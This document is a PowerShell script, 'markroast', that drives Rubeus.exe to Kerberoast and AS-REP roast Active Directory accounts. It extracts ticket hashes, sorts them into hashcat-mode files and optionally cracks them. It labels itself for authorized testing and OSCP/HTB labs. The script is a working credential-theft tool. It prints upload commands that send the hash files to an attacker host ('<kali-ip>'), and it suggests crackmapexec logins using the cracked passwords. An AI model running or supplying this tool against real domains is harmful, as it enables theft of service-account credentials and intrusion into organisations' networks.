<#
    markroast.ps1  --  Kerberoasting + AS-REP roasting wizard, clean output on
    top of real Rubeus.exe. Windows sibling of markkatz / markpeas-win. Does
    NOT reimplement TGS ticket request/extraction -- it drives the real
    Rubeus.exe engine (GhostPack) and reformats its output: splits RC4 vs AES
    hashes into separate hashcat-mode files (mixing them in one file silently
    wastes a cracking run), ranks accounts by crackability, and optionally
    auto-cracks.

        Authorized security testing / OSCP / HTB lab use only.

    Usage:
        powershell -ep bypass -f markroast.ps1 -Wizard
        powershell -ep bypass -f markroast.ps1 -Scope stats -RubeusPath .\Rubeus.exe
        powershell -ep bypass -f markroast.ps1 -Scope admin -Json out.json
        powershell -ep bypass -f markroast.ps1 -Scope user -User svc_vmwaresso
        powershell -ep bypass -f markroast.ps1 -Auto -Scope all -Wordlist rockyou.txt
        powershell -ep bypass -f markroast.ps1 -Scope asrep              # AS-REP roast, no valid creds needed at all
        powershell -ep bypass -f markroast.ps1 -Man                      # print the manual Rubeus/hashcat commands, run nothing
#>

[CmdletBinding()]
param(
    [string]$RubeusPath = "",
    [ValidateSet("stats", "all", "admin", "user", "asrep")]
    [string]$Scope = "",
    [string]$User = "",
    [switch]$Wizard,
    [switch]$Auto,
    [switch]$Man,
    [Alias("h")]
    [switch]$Help,
    [switch]$Exam,
    [switch]$NoColor,
    [string]$Json,
    [string]$HashFile,
    [string]$Wordlist,
    [string]$UploadUrl
)

if ($Help) {
    Write-Host "markroast -- Kerberoasting + AS-REP roasting wizard (Rubeus engine)"
    Write-Host ""
    Write-Host "USAGE"
    Write-Host "  powershell -ep bypass -f markroast.ps1 -Wizard"
    Write-Host "  powershell -ep bypass -f markroast.ps1 -Scope <stats|all|admin|user|asrep> [-User <name>]"
    Write-Host "  powershell -ep bypass -f markroast.ps1 -Auto -Scope all -Wordlist rockyou.txt"
    Write-Host "  powershell -ep bypass -f markroast.ps1 -Man"
    Write-Host ""
    Write-Host "SCOPES"
    Write-Host "  stats  kerberoast /stats           free recon, no tickets requested"
    Write-Host "  all    kerberoast /nowrap           request+crack every Kerberoastable account"
    Write-Host "  admin  kerberoast /ldapfilter:admincount=1 /nowrap   high-value accounts only"
    Write-Host "  user   kerberoast /user:<name> /nowrap               single named account"
    Write-Host "  asrep  asreproast /format:hashcat /nowrap   no valid creds needed at all"
    Write-Host ""
    Write-Host "OPTIONS"
    # Unary comma (,@(...)) on each row is required -- without it PowerShell
    # flattens the array-of-pairs into one flat list of strings when @()
    # collects statement output, silently turning $o[0]/$o[1] into character
    # indexing on a single string instead of the intended two-element pair.
    $opts = @(
        ,@("-Wizard",            "Interactive menu for scope selection")
        ,@("-Auto",              "Force non-interactive (implied when stdin isn't a terminal)")
        ,@("-Man",                "Print the manual command sequence only; run nothing")
        ,@("-Help, -h",           "This screen")
        ,@("-User <name>",        "Required for -Scope user; optional filter for -Scope asrep")
        ,@("-RubeusPath <path>",  "Path to Rubeus.exe (auto-discovered under C:\Tools if omitted)")
        ,@("-Json <path>",        "Write results as { Accounts, ModeFiles, UploadUrl } JSON")
        ,@("-HashFile <base>",    "Base name for exported hash files (default markroast_hashes)")
        ,@("-Wordlist <path>",    "If hashcat is on PATH, auto-crack and show cracked passwords")
        ,@("-UploadUrl <url>",    "Print ready-to-paste iwr -Method Put transfer commands")
        ,@("-Exam",                "Trim low-signal output (hides PwdLastSet)")
        ,@("-NoColor",             "Disable ANSI colour")
    )
    foreach ($o in $opts) { Write-Host ("  {0,-22}{1}" -f $o[0], $o[1]) }
    exit 0
}

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"

# ------------------------------------------------------------------ colour ----
function _c($t, $col) {
    if ($NoColor) { return $t }
    $map = @{ red=31; yel=33; grn=32; cyn=36; mag=35; wht=37; dim=90 }
    "$([char]27)[1;$($map[$col])m$t$([char]27)[0m"
}
function RED($t){_c $t 'red'}; function YEL($t){_c $t 'yel'}; function GRN($t){_c $t 'grn'}
function CYN($t){_c $t 'cyn'}; function MAG($t){_c $t 'mag'}; function DIM($t){_c $t 'dim'}
function Section($t) {
    Write-Host ""
    Write-Host (CYN ("== " + $t + " " + ("=" * [Math]::Max(2, 60 - $t.Length))))
}

$Interactive = (-not $Auto) -and ([Environment]::UserInteractive) -and (-not [Console]::IsInputRedirected)

# =============================================================== PRECHECKS ====
Write-Host (MAG "  ==== markroast :: Kerberoasting wizard (Rubeus engine) ====")
Write-Host "  user: $env:USERDOMAIN\$env:USERNAME   (no admin/elevation needed -- any domain user can Kerberoast)"

# Locate Rubeus.exe: explicit path -> same dir as this script -> PATH ->
# common OSCP/HTB Academy tool-drop locations -> bounded recursive search
# under C:\Tools. Each step is printed so auto-discovery is never silent
# magic -- you always see exactly where it found (or didn't find) the engine.
if (-not $RubeusPath) {
    $here = Join-Path (Split-Path -Parent $MyInvocation.MyCommand.Path) "Rubeus.exe"
    if (Test-Path $here) {
        $RubeusPath = $here
    } else {
        $onPath = Get-Command Rubeus.exe -ErrorAction SilentlyContinue
        if ($onPath) { $RubeusPath = $onPath.Source }
    }
    if (-not $RubeusPath) {
        $commonPaths = @(
            "C:\Tools\Rubeus.exe",
            "C:\Tools\Rubeus\Rubeus.exe",
            "$env:USERPROFILE\Desktop\Rubeus.exe",
            "$env:USERPROFILE\Downloads\Rubeus.exe"
        )
        foreach ($p in $commonPaths) {
            if (Test-Path $p) { $RubeusPath = $p; break }
        }
    }
    if (-not $RubeusPath -and (Test-Path "C:\Tools")) {
        Write-Host (DIM "  Rubeus.exe not in the usual spots -- searching C:\Tools (bounded depth)...")
        $found = Get-ChildItem -Path "C:\Tools" -Filter "Rubeus.exe" -Recurse -Depth 3 -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($found) { $RubeusPath = $found.FullName }
    }
    if ($RubeusPath) { Write-Host (DIM "  auto-discovered: $RubeusPath") }
}
if ((-not $RubeusPath -or -not (Test-Path $RubeusPath)) -and $Interactive) {
    Write-Host (YEL "  [!] Rubeus.exe not found anywhere searched (script dir, PATH, C:\Tools, Desktop, Downloads).")
    $typed = Read-Host "      Type the full path to Rubeus.exe (or leave blank to give up)"
    if ($typed -and (Test-Path $typed)) { $RubeusPath = $typed }
}
if (-not $RubeusPath -or -not (Test-Path $RubeusPath)) {
    Write-Host (RED "  [x] Rubeus.exe not found.")
    Write-Host (DIM "      Pass -RubeusPath <path> directly, or drop Rubeus.exe next to this script.")
    exit 1
}
Write-Host (DIM "  engine: $RubeusPath")

# =============================================================== -Man MODE ====
# Print the literal Rubeus/hashcat commands and run nothing -- for exam
# documentation, learning the manual technique, or a machine where the
# wrapper itself won't run (e.g. AV flags the script content).
if ($Man) {
    $hashBase = if ($HashFile) { $HashFile } else { "markroast_hashes" }
    Section "Manual Playbook (copy/paste -- nothing has been run)"
    Write-Host ""
    Write-Host (CYN "-- Kerberoasting (any domain user, no admin needed) --")
    Write-Host "  $RubeusPath kerberoast /stats"
    Write-Host "  $RubeusPath kerberoast /nowrap"
    Write-Host "  $RubeusPath kerberoast /ldapfilter:admincount=1 /nowrap"
    Write-Host ""
    Write-Host (CYN "-- AS-REP roasting (no valid creds needed at all, just a username) --")
    Write-Host "  $RubeusPath asreproast /format:hashcat /nowrap"
    Write-Host ""
    Write-Host (CYN "-- Split RC4/AES BEFORE cracking -- hashcat needs one mode per run --")
    Write-Host "  #   `$krb5tgs`$23`$...   -> Kerberoast RC4,    mode 13100"
    Write-Host "  #   `$krb5tgs`$17`$...   -> Kerberoast AES128, mode 19600"
    Write-Host "  #   `$krb5tgs`$18`$...   -> Kerberoast AES256, mode 19700"
    Write-Host "  #   `$krb5asrep`$23`$... -> AS-REP RC4,        mode 18200"
    Write-Host ""
    Write-Host (CYN "-- Transfer off-target, hashcat is almost never on a Windows box --")
    if ($UploadUrl) {
        Write-Host "  iwr -Method Put -InFile $hashBase.m13100.txt -Uri $UploadUrl/$hashBase.m13100.txt"
        Write-Host "  iwr -Method Put -InFile $hashBase.m18200.txt -Uri $UploadUrl/$hashBase.m18200.txt"
    } else {
        Write-Host "  iwr -Method Put -InFile $hashBase.m13100.txt -Uri http://<kali-ip>:8000/upload/$hashBase.m13100.txt"
    }
    Write-Host ""
    Write-Host (CYN "-- Crack, RC4 first --")
    Write-Host "  hashcat -m 13100 $hashBase.m13100.txt /usr/share/wordlists/rockyou.txt --potfile-path roast.pot --quiet"
    Write-Host "  hashcat -m 18200 $hashBase.m18200.txt /usr/share/wordlists/rockyou.txt --potfile-path asrep.pot --quiet"
    Write-Host ""
    Write-Host (DIM "  markroast -Man done. Nothing was executed.")
    exit 0
}

# =================================================================== WIZARD ====
if ($Wizard -or (-not $Scope -and $Interactive)) {
    Write-Host ""
    Write-Host "  What do you want to do?"
    Write-Host "    [1] Stats only -- list Kerberoastable accounts, no ticket requests (quiet recon first)"
    Write-Host "    [2] Roast everything (all SPN accounts with a Kerberoastable user)"
    Write-Host "    [3] Roast admincount=1 accounts only (high-value targets)"
    Write-Host "    [4] Roast a single named account"
    Write-Host "    [5] AS-REP roast -- no valid creds needed at all, just usernames"
    $choice = Read-Host "  Choice [1]"
    $Scope = switch ($choice) {
        "2" { "all" }; "3" { "admin" }; "4" { "user" }; "5" { "asrep" }; default { "stats" }
    }
    if ($Scope -eq "user" -and -not $User) {
        $User = Read-Host "  SamAccountName to roast"
    }
} elseif (-not $Scope) {
    $Scope = "stats"
}
if ($Scope -eq "user" -and -not $User) {
    Write-Host (RED "  [x] -Scope user requires -User <samaccountname>.")
    exit 1
}

# ============================================================== RUN RUBEUS ====
$rbArgs = New-Object System.Collections.Generic.List[string]
switch ($Scope) {
    "stats" { $rbArgs.Add("kerberoast"); $rbArgs.Add("/stats") }
    "admin" { $rbArgs.Add("kerberoast"); $rbArgs.Add("/ldapfilter:admincount=1"); $rbArgs.Add("/nowrap") }
    "user"  { $rbArgs.Add("kerberoast"); $rbArgs.Add("/user:$User"); $rbArgs.Add("/nowrap") }
    "all"   { $rbArgs.Add("kerberoast"); $rbArgs.Add("/nowrap") }
    "asrep" {
        $rbArgs.Add("asreproast"); $rbArgs.Add("/format:hashcat"); $rbArgs.Add("/nowrap")
        if ($User) { $rbArgs.Add("/user:$User") }
    }
}

Section "Running Rubeus ($Scope)"
Write-Host (DIM "  $RubeusPath $($rbArgs -join ' ')")
$rbArgsArr = $rbArgs.ToArray()
$raw = & $RubeusPath $rbArgsArr 2>$null | Out-String
if (-not $raw) {
    Write-Host (RED "  [x] Rubeus produced no output -- check the path/architecture and that you're on a domain-joined session.")
    exit 1
}

# ================================================================== PARSING ====
# Rubeus prints one "[*] SamAccountName : ..." block per account, ending at the
# next such marker or end of output -- same split-on-header approach as
# markkatz's LSASS parsing, just simpler since Rubeus kerberoast has no other
# command mixed into the same run to bleed sections together.
function Get-Field($block, $name) {
    $m = [regex]::Match($block, [regex]::Escape($name) + "\s*:\s*(.+)")
    if ($m.Success) { return $m.Groups[1].Value.Trim() }
    return $null
}

$accounts = @()
if ($Scope -ne "stats") {
    $isAsrep = $Scope -eq "asrep"
    $blocks = [regex]::Split($raw, "(?=\[\*\]\s*SamAccountName\s*:)")
    foreach ($b in $blocks) {
        if ($b -notmatch "\[\*\]\s*SamAccountName\s*:") { continue }
        $sam  = Get-Field $b "SamAccountName"
        $spn  = Get-Field $b "ServicePrincipalName"
        $pwdLastSet = Get-Field $b "PwdLastSet"
        $etype = Get-Field $b "Supported ETypes"
        # Kerberoast hashes are labelled "Hash : $krb5tgs$..."; AS-REP hashes
        # print as a bare "$krb5asrep$..." line with no "Hash :" label, so
        # match on the token prefix directly rather than the field name.
        if ($isAsrep) {
            $hashMatch = [regex]::Match($b, "(\`$krb5asrep\`$[0-9]+\`$.+)")
        } else {
            $hashMatch = [regex]::Match($b, "Hash\s*:\s*(\`$krb5tgs\`$[0-9]+\`$.+)")
        }
        if (-not $sam -or -not $hashMatch.Success) { continue }
        $hash = $hashMatch.Groups[1].Value.Trim()

        # hash type prefix tells us the real hashcat mode. Kerberoast:
        # $krb5tgs$23$ = RC4, $krb5tgs$17$/$18$ = AES128/256. AS-REP:
        # $krb5asrep$23$ = RC4 (mode 18200) -- AES AS-REP isn't given a
        # dedicated hashcat mode the way Kerberoast AES is, so those are left
        # unmapped/flagged like any other unrecognised etype. Mixing hashcat
        # modes in one run is a silent no-op for the mismatched hashes, so
        # this is tracked per-account regardless of which roast type it is.
        $typeMatch = [regex]::Match($hash, '^\$krb5(?:tgs|asrep)\$(\d+)\$')
        $etypeCode = if ($typeMatch.Success) { $typeMatch.Groups[1].Value } else { $null }
        $hashcatMode = if ($isAsrep) {
            switch ($etypeCode) { "23" { 18200 }; default { $null } }
        } else {
            switch ($etypeCode) {
                "23" { 13100 }   # RC4
                "17" { 19600 }   # AES128
                "18" { 19700 }   # AES256
                default { $null }
            }
        }

        $accounts += [pscustomobject]@{
            SamAccountName = $sam
            SPN            = $spn
            RoastType      = if ($isAsrep) { "asrep" } else { "kerberoast" }
            PwdLastSet     = $pwdLastSet
            ETypes         = $etype
            Hash           = $hash
            EtypeCode      = $etypeCode
            HashcatMode    = $hashcatMode
        }
    }
    # @() wrap: piping zero objects through Sort-Object and reassigning yields
    # $null, not @() -- which then serializes to JSON `null` instead of `[]`.
    $accounts = @($accounts | Sort-Object SamAccountName -Unique)
}

# ================================================================== OUTPUT =====
$roastLabel = if ($Scope -eq "asrep") { "AS-REP roastable" } else { "Kerberoastable" }
if ($Scope -eq "stats") {
    Section "Kerberoastable Accounts (stats only, no tickets requested)"
    Write-Host ($raw -split "`n" | Select-Object -Skip 1 | Out-String)
} elseif ($accounts.Count -gt 0) {
    Section "$roastLabel Accounts Found"
    foreach ($a in $accounts) {
        $modeLabel = switch ($a.EtypeCode) {
            "23" { GRN "RC4 (fast to crack)" }
            "17" { if ($isAsrep) { DIM "AES128 (no standard hashcat mode)" } else { YEL "AES128 (slow)" } }
            "18" { if ($isAsrep) { DIM "AES256 (no standard hashcat mode)" } else { YEL "AES256 (slow)" } }
            default { DIM "unknown etype" }
        }
        Write-Host "  $(GRN $a.SamAccountName)  $modeLabel"
        if ($a.SPN) { Write-Host "    spn         : $($a.SPN)" }
        if (-not $Exam) { Write-Host "    pwd last set: $($a.PwdLastSet)" }
    }
} else {
    Write-Host (DIM "  No $roastLabel accounts recovered for this scope.")
}

# --------------------------------------------------------- hash file export ---
$cracked = @{}
$modeFiles = @{}
if ($accounts.Count -gt 0) {
    if (-not $HashFile) { $HashFile = "markroast_hashes" }
    $byMode = $accounts | Where-Object HashcatMode | Group-Object HashcatMode
    foreach ($grp in $byMode) {
        $mode = $grp.Name
        $file = "$HashFile.m$mode.txt"
        $grp.Group | ForEach-Object { $_.Hash } | Sort-Object -Unique | Out-File -Encoding ascii $file
        $modeFiles[$mode] = $file
        Write-Host (DIM "  wrote $($grp.Count) hash(es) -> $file  (hashcat -m $mode $file <wordlist>)")
    }
    $unknownCount = ($accounts | Where-Object { -not $_.HashcatMode }).Count
    if ($unknownCount -gt 0) {
        Write-Host (YEL "  [i] $unknownCount hash(es) had an unrecognised etype prefix -- not written to a mode file, check manually.")
    }

    # ------------------------------------------------------- hashcat auto-crack -
    # hashcat is almost never installed on a Windows target -- check for it
    # regardless of whether -Wordlist was passed, so we can tell you to
    # transfer the hashes off-target instead of leaving you to work that out
    # yourself after the fact.
    $hashcatExe = (Get-Command hashcat.exe -ErrorAction SilentlyContinue).Source
    $crackedLocally = $false
    if ($Wordlist -and $hashcatExe) {
        if (-not (Test-Path $Wordlist)) {
            Write-Host (YEL "  [i] -Wordlist path not found ($Wordlist) -- skipping auto-crack.")
        } else {
            foreach ($mode in $modeFiles.Keys) {
                $file = $modeFiles[$mode]
                Write-Host (DIM "  running hashcat -m $mode against $file ...")
                $potfile = "$file.pot"
                & $hashcatExe -m $mode $file $Wordlist --potfile-path $potfile --quiet 2>$null | Out-Null
                if (Test-Path $potfile) {
                    Get-Content $potfile | ForEach-Object {
                        $parts = $_ -split ':', 2
                        if ($parts.Count -eq 2) { $cracked[$parts[0]] = $parts[1] }
                    }
                }
            }
            Write-Host (DIM "  hashcat done -- $($cracked.Count) hash(es) cracked across all modes.")
            $crackedLocally = $true
        }
    }

    if (-not $crackedLocally) {
        Write-Host ""
        if (-not $hashcatExe) {
            Write-Host (YEL "  [i] hashcat.exe isn't on this machine (expected -- targets rarely have it). Crack on your attacker box instead:")
        } else {
            Write-Host (YEL "  [i] No -Wordlist given -- pass one to crack here, or crack on your attacker box:")
        }
        foreach ($mode in $modeFiles.Keys) {
            $file = $modeFiles[$mode]
            if ($UploadUrl) {
                Write-Host "    $(DIM "-> iwr -Method Put -InFile $file -Uri $UploadUrl/$file")"
            } else {
                Write-Host "    $(DIM "-> copy $file off-target (e.g. markserve upload), then: hashcat -m $mode $file <wordlist>")"
            }
        }
    }
}

# Fold cracked passwords back onto each account object so -Json (and any
# orchestrator reading it back, e.g. markad) sees the crack result without
# re-parsing hashcat output itself.
foreach ($a in $accounts) {
    $a | Add-Member -NotePropertyName CrackedPassword -NotePropertyValue $cracked[$a.Hash] -Force
}

if ($Json) {
    # Wrapped (not a bare array) so an orchestrator like markad can also read
    # back which mode file maps to which hashcat -m number, instead of having
    # to guess/reconstruct the filenames itself.
    [pscustomobject]@{
        Accounts  = $accounts
        ModeFiles = $modeFiles
        UploadUrl = $UploadUrl
    } | ConvertTo-Json -Depth 4 | Out-File -Encoding utf8 $Json
    Write-Host (DIM "  wrote $Json")
}

# ============================================================ RANKED SUMMARY ===
if ($Scope -ne "stats") {
    Section "Summary - Ranked Next Steps"
    Write-Host "  $($accounts.Count) $roastLabel account(s) found."
    if ($accounts.Count -eq 0) {
        Write-Host (DIM "  Raw Rubeus output follows in case parsing missed a non-standard format:")
        Write-Host (DIM ($raw -split "`n" | Select-Object -First 30 | Out-String))
    } else {
        # Driven by the already-computed per-account HashcatMode, not
        # re-derived from EtypeCode -- AS-REP RC4 (mode 18200) and Kerberoast
        # RC4 (mode 13100) share EtypeCode "23" but need different hashcat
        # commands, so re-deriving from EtypeCode alone would print the wrong
        # mode number for AS-REP accounts.
        $fast = $accounts | Where-Object { $_.HashcatMode -in @(13100, 18200) }
        $slow = $accounts | Where-Object { $_.HashcatMode -in @(19600, 19700) }
        $unmapped = $accounts | Where-Object { -not $_.HashcatMode }

        if ($fast) {
            Write-Host (RED "  Fast to crack (RC4) -- start here:")
            foreach ($a in $fast) {
                $pw = $cracked[$a.Hash]
                Write-Host "    * $($a.SamAccountName)$(if ($pw) { "  $(GRN "cracked -> $pw")" })"
                if ($pw) {
                    Write-Host "      $(DIM "-> crackmapexec smb <targets> -u $($a.SamAccountName) -p '$pw'")"
                } else {
                    Write-Host "      $(DIM "-> hashcat -m $($a.HashcatMode) $($modeFiles["$($a.HashcatMode)"]) <wordlist>")"
                }
            }
        }
        if ($slow) {
            Write-Host (YEL "  Slow to crack (AES) -- try only if the fast ones fail; budget real GPU time:")
            foreach ($a in $slow) {
                $pw = $cracked[$a.Hash]
                Write-Host "    * $($a.SamAccountName)$(if ($pw) { "  $(GRN "cracked -> $pw")" })"
                if (-not $pw) { Write-Host "      $(DIM "-> hashcat -m $($a.HashcatMode) $($modeFiles["$($a.HashcatMode)"]) <wordlist>")" }
            }
        }
        if ($unmapped) {
            Write-Host (DIM "  No standard hashcat mode for these (unrecognised or unsupported etype) -- check manually:")
            foreach ($a in $unmapped) { Write-Host "    * $($a.SamAccountName)  ($($a.ETypes))" }
        }
    }
}

Write-Host ""
Write-Host (DIM "  markroast done. RC4 hashes crack fast -- start there before burning time on AES.")
